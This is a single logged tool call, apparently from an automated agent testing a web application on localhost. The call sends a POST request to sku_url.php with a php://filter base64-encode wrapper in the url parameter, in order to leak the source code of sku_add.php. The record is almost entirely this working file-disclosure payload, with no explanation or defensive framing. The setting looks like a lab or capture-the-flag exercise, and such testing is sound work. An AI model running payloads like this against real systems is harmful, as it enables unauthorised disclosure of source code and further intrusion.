# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, observe if php filter wrapper returns base64 encoded source code for sku_add.php","directly_call_identifier":"probe_php_filter_source_leak_sku_add","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3Dsku_add.php","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

